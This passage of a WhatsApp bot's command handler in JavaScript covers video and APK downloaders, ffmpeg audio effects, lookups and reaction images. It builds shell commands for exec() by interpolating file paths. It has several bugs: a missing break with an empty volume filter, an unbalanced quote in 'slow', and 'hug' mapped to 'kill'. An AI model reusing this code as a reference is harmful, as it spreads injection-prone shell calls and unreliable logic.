            return reply('❌ *Please provide a valid Facebook URL.*');
        }

        await conn.sendMessage(m.chat, { react: { text: '⏳', key: m.key } });

        try {
            if (!global.PriceApi || !global.PriceKey) {
                throw new Error('PriceApi / PriceKey is not set in developer.js');
            }

            const apiUrl = `${String(global.PriceApi).replace(/\/+$/, '')}/downloader/facebook`;
            const { data } = await axios.get(apiUrl, {
                params: { apikey: global.PriceKey, url },
                timeout: 60000,
                headers: {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
                }
            });

            const r = data?.result;
            const videoUrl = r?.hd_video || r?.sd_video;

            if (!data?.success || !r || !videoUrl) {
                await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
                return reply('❌ Failed to fetch Facebook video. Check the URL and try again.');
            }

            const title = r.title || 'Facebook Video';

            await conn.sendMessage(m.chat, {
                video: { url: videoUrl },
                mimetype: 'video/mp4',
                fileName: `facebook_${Date.now()}.mp4`,
                caption: `📹 *${title}*\n\n> ${global.wm || global.botname || 'Jexploit'}`
            }, { quoted: m });

            await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

        } catch (error) {
            console.error('Facebook error:', error.message);
            await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
            reply(`❌ Error: ${error.message}`);
        }
}
break
case 'capcut':
case 'cc':
case 'capcutdl':
    if (!text) return reply("*Please provide a CapCut template URL.*`");
    
    try {
        await reply("📥 Downloading CapCut template...");
        
        const response = await fetch(`${global.mess.siputzx}/api/d/capcut?url=${encodeURIComponent(text)}`);
        const data = await response.json();
        
        if (!data.status || !data.data || !data.data.originalVideoUrl) {
            return reply("*Failed to download CapCut template. Check the URL*.");
        }
        
        const { title, originalVideoUrl, authorName } = data.data;
        
        await conn.sendMessage(m.chat, {
            video: { url: originalVideoUrl },
            caption: `📹 *CapCut Template*\n📝 ${title || 'No title'}\n👤 By: ${authorName || 'Unknown'}\n\n> ${global.wm || ''}`
        }, { quoted: m });
        
        await conn.sendMessage(m.chat, { 
            react: { text: "✅", key: m.key } 
        });
        
    } catch (error) {
        console.error('CapCut download error:', error);
        reply("*Error downloading CapCut template. Try again later.*");
        await conn.sendMessage(m.chat, { 
            react: { text: "❌", key: m.key } 
        });
  }
  
break
case 'twitter':
case 'x': {
    if (!text) return reply(`*Please provide Twitter link or url!*`);

    try {
        // React while processing
        await conn.sendMessage(m.chat, { react: { text: "⏳", key: m.key } });

        // API URL
        const apiUrl = `https://api.siputzx.my.id/api/d/twitter?url=${encodeURIComponent(text)}`;
        
        // Fetch response
        const response = await fetch(apiUrl);
        const data = await response.json();

        if (data.status && data.data && data.data.downloadLink) {
            // Send video
            await conn.sendMessage(
                m.chat,
                {
                    video: { url: data.data.downloadLink },
                    mimetype: 'video/mp4',
                    caption: `*${data.data.videoTitle || 'Twitter Video'}*\n\n${global.wm || ''}`
                },
                { quoted: m }
            );
            
            // Success reaction
            await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });
        } else {
            throw new Error('No video found');
        }
        
    } catch (error) {
        console.error('Twitter command error:', error);
        await conn.sendMessage(m.chat, { react: { text: "❌", key: m.key } });
        reply(mess.error);
    }
}
break
case 'tiktok':
case 'tt': {
    if (!text) return reply(conn, `Use: ${prefix + command} <tiktok_link>`, m)
    
    await reply(`Please wait ${global.botname} 💪 its fetching your video...`)
    
    
    try {
        let data = await fg.tiktok(text)
        let json = data.result
        let caption = `[ TIKTOK DOWNLOAD ]\n\n`
        caption += `◦ *ID*: ${json.id}\n`
        caption += `◦ *Username*: ${json.author?.nickname || 'N/A'}\n`
        caption += `◦ *Title*: ${json.title || 'No title'}\n`
        caption += `◦ *Likes*: ${json.digg_count || 0}\n`
        caption += `◦ *Comments*: ${json.comment_count || 0}\n`
        caption += `◦ *Shares*: ${json.share_count || 0}\n`
        caption += `◦ *Plays*: ${json.play_count || 0}\n`
        caption += `◦ *Created*: ${json.create_time || 'Unknown'}\n`
        caption += `◦ *Size*: ${json.size || 'Unknown'}\n`
        caption += `◦ *Duration*: ${json.duration || 'Unknown'} seconds`
        
        if (json.images) {
            // Handle image slideshow
            for (let imageUrl of json.images) {
                await conn.sendMessage(m.chat, { 
                    image: { url: imageUrl },
                    caption: caption
                }, { quoted: m })
                await sleep(2000) // Delay between images
            }
        } else if (json.play) {
            // Handle video
            await conn.sendMessage(m.chat, { 
                video: { url: json.play }, 
                mimetype: 'video/mp4',
                caption: caption
            }, { quoted: m })
            
            // Send music separately if available
            if (json.music) {
                await sleep(3000)
                await conn.sendMessage(m.chat, { 
                    audio: { url: json.music },
                    mimetype: 'audio/mpeg'
                }, { quoted: m })
            }
        } else {
            await reply(bot, 'Failed to download TikTok content. The link might be invalid or private.', m)
        }
    } catch (error) {
        console.error('TikTok Error:', error)
        await reply(bot, 'Error downloading TikTok content. Please try again later or check the link.', m)
    }
}
break
case "tiktok2": {
if (!args[0]) return reply('*Please provide a TikTok video url!*');
    
    try {
      let apiUrl = await fetchJson(`https://api-aswin-sparky.koyeb.app/api/downloader/tiktok?url=${args[0]}`);
      
      await conn.sendMessage(
        m.chat,
        {
          caption: global.wm,
          video: { url: apiUrl.data.video },
          fileName: "video.mp4",
          mimetype: "video/mp4",
        },
        { quoted: m }
      );
    } catch (error) {
      reply(mess.error);
    }
}
break 
case 'tiktoksearch':
case 'tts': {
    const query = args.join(" "); 
        if (!query) return reply("*Please provide a search term. Example: `.tiktoksearch keizzah4189*`");
    
    try {
      const response = await fetch(`${global.api}/search/tiktoksearch?query=${encodeURIComponent(query)}`);
      const data = await response.json();
      
      if (!data.status || !data.result?.length) {
        return reply(`❌ No TikTok videos found for "${query}"`);
      }
      
      let message = `*TikTok Search Results for "${query}"*\n\n`;
      message += `*📊 Found:* ${data.result.length} videos\n\n`;
      
      data.result.slice(0, 5).forEach((video, i) => {
        message += `*${i + 1}. Video*\n`;
        message += `👤 *Author:* ${video.author?.nickname || 'Unknown'}\n`;
        message += `🌍 *Region:* ${video.region || 'N/A'}\n`;
        message += `⏱️ *Duration:* ${video.duration || 0} seconds\n`;
        if (video.title) message += `📝 *Title:* ${video.title.substring(0, 50)}${video.title.length > 50 ? '...' : ''}\n`;
        message += `🎬 *Watch:* ${video.play}\n`;
        if (video.music) message += `🎵 *Audio:* ${video.music}\n`;
        message += `\n`;
      });
      
      message += `\n_Showing top 5 results. Use .ttdl [video_url] to download._`;
      
      reply(message);
    } catch (error) {
      console.error('TikTok Search Error:', error);
      reply("❌ Error searching TikTok. Try again later.");
    }
}
break
case "tiktokaudio": {
if (!args[0]) return reply('*Please provide a TikTok audio url!*');
    
    try {
      let apiUrl = await fetchJson(`https://api-aswin-sparky.koyeb.app/api/downloader/tiktok?url=${args[0]}`);
      
      await conn.sendMessage(
        m.chat,
        {
          audio: { url: apiUrl.data.audio },
          fileName: "tiktok.mp3",
          mimetype: "audio/mpeg",
        },
        { quoted: m }
      );
    } catch (error) {
      reply(global.mess.error);
    }
}
break
case 'apkdl': 
case 'apk': {
    const appName = args.join(' ');
    
    if (!appName) {
        return reply("*Please provide an app name.\n\nExample: .apk whatsapp*");
    }
    
    try {
        await conn.sendPresenceUpdate('composing', from);
        
        const apiUrl = `https://api.princetechn.com/api/download/apkdl?apikey=prince&appName=${encodeURIComponent(appName)}`;
        const { data } = await axios.get(apiUrl, { timeout: 15000 });
        
        if (data && data.success && data.result) {
            const result = data.result;
            const apkUrl = result.download_url;
            
            await conn.sendMessage(from, { 
                document: { url: apkUrl },
                mimetype: 'application/vnd.android.package-archive',
                fileName: `${result.appname}.apk`,
                caption: `📱 *${result.appname}*\n👨‍💻 Developer: ${result.developer}`
            }, { quoted: m });
        } else {
            reply(`APK for "${appName}" not found.`);
        }
    } catch (error) {
        console.error('APK error:', error.message);
        reply("Error fetching APK. Please try again later!");
    }
    
}
break
case 'bass': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    exec(`ffmpeg -i ${mediaPath} -af equalizer=f=54:width_type=o:width=2:g=20 ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  break;
}
case "blown": {
  try {
  const quoted = m.quoted ? m. 
  quoted : null;
  const mime = quoted?.
  mimetype || "";
  if (!quoted || !/audio/.test(mime)) {
    return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    // Different filter for treble
    exec(`ffmpeg -i ${mediaPath} -af atempo=4/4,asetrate=44500*2/3 ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  
}
break
case 'earrape': {
try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    // Different filter for treble
    exec(`ffmpeg -i ${mediaPath} -af volume=12 ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  
}
break
case "volaudio": {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to adjust volume.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    // Different filter for treble
    exec(`ffmpeg -i ${mediaPath} -filter:a volume= ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  
}
case 'treble': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    // Different filter for treble
    exec(`ffmpeg -i ${mediaPath} -af equalizer=f=10000:width_type=o:width=2:g=15 ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  
}
break
case 'fast': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    exec(`ffmpeg -i ${mediaPath} -filter:a "atempo=1.5" ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  break;
}
case 'slow': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    // Different filter for treble
    exec(`ffmpeg -i ${mediaPath}  -filter:a "atempo=0.8 ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  
}
break
case 'reverse': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    exec(`ffmpeg -i ${mediaPath} -filter_complex "areverse" ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  break;
}
case 'echo': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    exec(`ffmpeg -i ${mediaPath} -filter:a "aecho=0.8:0.9:1000:0.3" ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  break;
}

case 'robot': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    exec(`ffmpeg -i ${mediaPath} -filter_complex "afftfilt=real='hypot(re,im)*sin(0)':imag='hypot(re,im)*cos(0)':win_size=512:overlap=0.75" ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  break;
}
case 'deep': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    exec(`ffmpeg -i ${mediaPath} -filter:a "asetrate=44100*0.7,aresample=44100" ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  break;
}
case 'chipmunk': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    exec(`ffmpeg -i ${mediaPath} -filter:a "asetrate=44100*1.5,aresample=44100" ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  break;
}
case 'nightcore': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to modify it.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    exec(`ffmpeg -i ${mediaPath} -filter:a "atempo=1.06,asetrate=44100*1.25" ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  break;
}
case 'instrumental': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to extract instrumental.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    // Using the karaoke filter to remove vocals (center channel removal)
    exec(`ffmpeg -i ${mediaPath} -af "pan=stereo|c0=c0|c1=c1,aresample=async=1:first_pts=0" ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  break;
}
case 'vocalremove': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to remove vocals.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    // More advanced vocal removal technique
    exec(`ffmpeg -i ${mediaPath} -af "pan=stereo|c0=c0|c1=-1*c1" ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  break;
}
case 'karaoke': {
  try {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted || !/audio/.test(mime)) {
      return reply(`Reply to an *audio file* with *${prefix + command}* to create karaoke version.`);
    }

    const mediaPath = await conn.downloadAndSaveMediaMessage(quoted);
    const outputPath = getRandom('.mp3');

    // Different approach to vocal removal
    exec(`ffmpeg -i ${mediaPath} -af "stereotools=mode=ms>lr" ${outputPath}`, (error) => {
      fs.unlinkSync(mediaPath);
      if (error) return reply(error.toString());

      const audioBuffer = fs.readFileSync(outputPath);
      conn.sendMessage(m.chat, { audio: audioBuffer, mimetype: 'audio/mpeg' }, { quoted: m });
      fs.unlinkSync(outputPath);
    });
  } catch (err) {
    reply(err.toString());
  }
  break;
}
case 'wallpaper':
case 'wall': { 
const query = args.join(" ");
    if (!query) {
        return reply("Please provide a search query.\n\nExample: .wallpaper Sunset Scenes");
    }
    
    try {
        await conn.sendPresenceUpdate('composing', from);
        
        const apiUrl = `https://api.princetechn.com/api/search/wallpaper?apikey=prince&query=${encodeURIComponent(query)}`;
        const { data } = await axios.get(apiUrl, { timeout: 15000 });
        
        if (data && data.success && data.results && data.results.length > 0) {
            const randomIndex = Math.floor(Math.random() * data.results.length);
            const wallpaper = data.results[randomIndex];
            const imageUrl = wallpaper.image[0];
            
            const caption = `🖼️ *Wallpaper*\n\n📌 *Type:* ${wallpaper.type}\n🔍 *Search:* ${query}`;
            
            await conn.sendMessage(from, {
                image: { url: imageUrl },
                caption: caption
            }, { quoted: m });
        } else {
            reply(`❌ No wallpapers found for "${query}".`);
        }
    } catch (error) {
        console.error('Wallpaper error:', error.message);
        reply("❌ Error fetching wallpaper. Please try again later!");
    }
    
}
break
case "wikipedia":
case "wiki": {    
    if (!text) return reply("📌 *Enter a search query.*\n\nExample: .wikipedia Elon Musk");

    try {
        const apiUrl = `https://api.princetechn.com/api/search/wikimedia?apikey=prince&title=${encodeURIComponent(text)}`;
        const { data } = await axios.get(apiUrl, { timeout: 15000 });
        
        if (data && data.success && data.results) {
            const result = data.results;
            const imageUrl = result.originalImage?.source || result.thumbnail?.source;
            
            const caption = `📌 *Title:* ${result.title}\n\n📝 *Description:* ${result.description || 'No description available'}\n\n📖 *Extract:* ${result.extract || 'No extract available'}\n\n🔗 *Source:* ${result.pageUrl}\n📅 *Last Modified:* ${result.lastModified || 'Unknown'}`;
            
            if (imageUrl) {
                await conn.sendMessage(m.chat, {
                    image: { url: imageUrl },
                    caption: caption
                }, { quoted: m });
            } else {
                reply(caption);
            }
        } else {
            reply(`❌ *No Wikipedia results found for "${text}".*`);
        }
    } catch (error) {
        console.error('Wikipedia error:', error.message);
        reply("❌ *An error occurred while fetching Wikipedia results.*");
    }
    
}
break
case "remini": {
    const quoted = m.quoted ? m.quoted : null;
    const mime = quoted?.mimetype || "";

    if (!quoted) return reply("📌 *Send or reply to an image.*");
    if (!/image/.test(mime)) return reply(`📌 *Send or reply to an image with caption:* ${prefix + command}`);

    try {
        await reply("*Enhancing image... Please wait.*");
        const imageUrl = await handleMediaUpload(quoted, conn, mime);
        
        if (!imageUrl || imageUrl.includes('exceeds the limit')) {
            return reply("*Failed to upload image. Try again.*");
        }
        
        const reminiUrl = `https://apis.davidcyril.name.ng/remini?url=${encodeURIComponent(imageUrl)}`;
        const response = await axios.get(reminiUrl, {
            responseType: 'arraybuffer'
        });
        
        // Send the enhanced image directly
        await conn.sendMessage(m.chat, { 
            image: Buffer.from(response.data), 
            caption: "✅ *Image enhanced successfully!*" 
        }, { quoted: m });
        
    } catch (error) {
        console.error('Remini error:', error);
        reply("❌ *An error occurred while enhancing the image.*");
    }
   
}
break
case 'editimage':
case 'imageedit':
case 'nanobanana': {
    if (!m.quoted) return reply(`Reply to an image with: ${prefix}editimage make her hair blue`);

    const mime = m.quoted.mimetype || m.quoted.msg?.mimetype;
    if (!/image/.test(mime)) return reply(`Please reply to an image.`);

    const prompt = args.join(" ");
    if (!prompt) return reply(`Example: ${prefix}editimage make her hair blue`);

    try {
        await reply(`Editing image with prompt: "${prompt}"...`);

        // Use handleMediaUpload to upload image
        const imageUrl = await handleMediaUpload(m.quoted, conn, mime);
        
        if (!imageUrl || imageUrl.includes('exceeds the limit')) {
            return reply(`Failed to upload image. Try again.`);
        }

        const apiUrl = `https://apis.davidcyril.name.ng/nanobanana?url=${encodeURIComponent(imageUrl)}&prompt=${encodeURIComponent(prompt)}`;
        const response = await axios.get(apiUrl);

        if (!response.data?.success || !response.data?.result?.image) {
            return reply(`Failed to edit image.`);
        }

        await conn.sendMessage(m.chat, {
            image: { url: response.data.result.image },
            caption: `✅ Edited: ${prompt}\n> ${global.wm}`
        }, { quoted: m });

    } catch (error) {
        console.error('Edit image error:', error.message);
        reply(`Error: ${error.message}`);
    }
    
}
break
case "currency":
case "convert":
case "cur": {
    if (!text) return reply(`📌 *Currency Converter*\n\nUsage: ${prefix}convert <amount> <from> <to>\n\nExample:\n${prefix}convert 100 USD EUR\n${prefix}convert 50 GBP JPY\n${prefix}cur 1000 UGX KES`);

    const args = text.trim().split(/\s+/);
    if (args.length < 3) {
        return reply(`❌ *Invalid format!*\n\nUsage: ${prefix}convert <amount> <from> <to>\n\nExample: ${prefix}convert 100 USD EUR`);
    }

    const amount = parseFloat(args[0]);
    const from = args[1].toUpperCase();
    const to = args[2].toUpperCase();

    if (isNaN(amount)) {
        return reply(`*Invalid amount!*\n\nPlease provide a valid number.\nExample: ${prefix}convert 100 USD EUR`);
    }

    try {
        await reply(`*Converting ${amount} ${from} to ${to}...*`);

        const apiUrl = `https://apis.davidcyril.name.ng/tools/convert?amount=${amount}&from=${from}&to=${to}`;
        const response = await axios.get(apiUrl);

        if (response.data?.success && response.data?.result) {
            reply(`💱 *Currency Conversion*\n\n${response.data.result}`);
        } else {
            reply(`*Conversion failed!*\n\nPlease check the currency codes.\nExample: ${prefix}convert 100 USD EUR`);
        }
    } catch (error) {
        console.error('Currency error:', error);
        reply(`*Error converting currency.*\nPlease try again later.`);
    }
  
}
break
case "currencies":
case "curlist":
case "listcur": {
    if (!Access) return reply(mess.owner);
    
    try {
        await reply("*Fetching currency list...*");
        
        const apiUrl = "https://apis.davidcyril.name.ng/tools/currencies";
        const response = await axios.get(apiUrl);
        
        if (response.data?.success && response.data?.currencies) {
            const currencies = response.data.currencies;
            
            // Format the list in chunks
            let message = `💱 *SUPPORTED CURRENCIES*\n\n📊 *Total:* ${currencies.length} currencies\n\n`;
            
            // Group currencies in rows of 8
            let line = "";
            for (let i = 0; i < currencies.length; i++) {
                line += `• ${currencies[i]}  `;
                if ((i + 1) % 8 === 0 || i === currencies.length - 1) {
                    message += line + "\n";
                    line = "";
                }
            }
            
            message += `\n📌 *Usage:* ${prefix}convert <amount> <from> <to>\n📌 *Example:* ${prefix}convert 100 USD EUR`;
            
            // Send message (split if too long)
            if (message.length > 4000) {
                const parts = message.match(/[\s\S]{1,4000}/g);
                for (const part of parts) {
                    await reply(part);
                }
            } else {
                await reply(message);
            }
        } else {
            reply("*Failed to fetch currency list.*");
        }
    } catch (error) {
        console.error('Currency list error:', error);
        reply("*Error fetching currency list.*\nPlease try again later.");
    }
    
}
break
case 'kiss':
case 'cium':
case 'beso':
await fetchReactionImage({ conn, m, reply, command: 'kiss' });
break;
case "cry": {
await fetchImageReaction({ conn, m, reply, command: 'cry' });
}
break
case "blush": {
await fetchReactionImage({ conn, m, reply, command: 'blush'});
}
break
case 'dance': {
await fetchReactionImage ({ conn, m, reply, command: 'dance'})
}
break
case "kill": {
await fetchReactionImage ({ conn, m, reply, command: 'kill'})
}
break
case "hug": {
await fetchReactionImage ({ conn, m, reply, command: 'kill'})
}
break
case "kick3": {
await fetchReactionImage ({ conn, m, reply, command: 'kick3'})
}
break
case "slap": {
await fetchReactionImage ({ conn, m, reply, command: 'slap'})
}
break
case "happy": {
await fetchReactionImage ({ conn, m, reply, command: 'happy'})
}
break
case 'bully': {
await fetchReactionImage ({ conn, m, reply, command: 'bully'})
}
break
case "pat":
case "headpat":
case "pet":
await fetchReactionImage({ conn, m, reply, command: 'pat' });
break;
case "poke":
case "pokes":
await fetchReactionImage({ conn, m, reply, command: 'poke' });
break;
case "smile":
case "smiling":
await fetchReactionImage({ conn, m, reply, command: 'smile' });
break;
case "wave":
case "waving":
case "bye":
await fetchReactionImage({ conn, m, reply, command: 'wave' });
break;
case "cuddle":
case "snuggle":
await fetchReactionImage({ conn, m, reply, command: 'cuddle' });
break;
case "highfive":
case "high-five":
case "hi5":
await fetchReactionImage({ conn, m, reply, command: 'highfive' });
break;
case "lick":
await fetchReactionImage({ conn, m, reply, command: 'lick' });
break;
case "bite":
case "biting":
await fetchReactionImage({ conn, m, reply, command: 'bite' });
break;
case "glomp":
case "tacklehug":
await fetchReactionImage({ conn, m, reply, command: 'glomp' });
break;
case "bonk":
case "hit":
await fetchReactionImage({ conn, m, reply, command: 'bonk' });
break;
case "yeet":
case "throw":
await fetchReactionImage({ conn, m, reply, command: 'yeet' });
break;
case "smug":
case "smirking":
await fetchReactionImage({ conn, m, reply, command: 'smug' });
break;
case "nom":
case "eat":
await fetchReactionImage({ conn, m, reply, command: 'nom' });
break;
case "sleepy":
case "sleep":
await fetchReactionImage({ conn, m, reply, command: 'sleepy' });
break;
case "facepalm":
case "palm":
await fetchReactionImage({ conn, m, reply, command: 'facepalm' });
break;
case "wink":
case "winking":
await fetchReactionImage({ conn, m, reply, command: 'wink' });
break;
case "shy":
case "shyness":
await fetchReactionImage({ conn, m, reply, command: 'shy' });
break;
case "stare":
case "staring":
await fetchReactionImage({ conn, m, reply, command: 'stare' });
break;
case "thinking":
case "think":
await fetchReactionImage({ conn, m, reply, command: 'thinking' });
break;
case "shoot":
case "gun":
await fetchReactionImage({ conn, m, reply, command: 'shoot' });
break;
case "run":
case "running":
await fetchReactionImage({ conn, m, reply, command: 'run' });
break;
case "shrug":
case "idk":
await fetchReactionImage({ conn, m, reply, command: 'shrug' });
break;
case "panic":
case "panicking":
await fetchReactionImage({ conn, m, reply, command: 'panic' });
break;
case "tease":
case "teasing":
await fetchReactionImage({ conn, m, reply, command: 'tease' });
break;
case "shiver":
case "cold":
await fetchReactionImage({ conn, m, reply, command: 'shiver' });
break;
case "bored":
case "boring":
await fetchReactionImage({ conn, m, reply, command: 'bored' });
break;
case "scream":
case "yell":
await fetchReactionImage({ conn, m, reply, command: 'scream' });
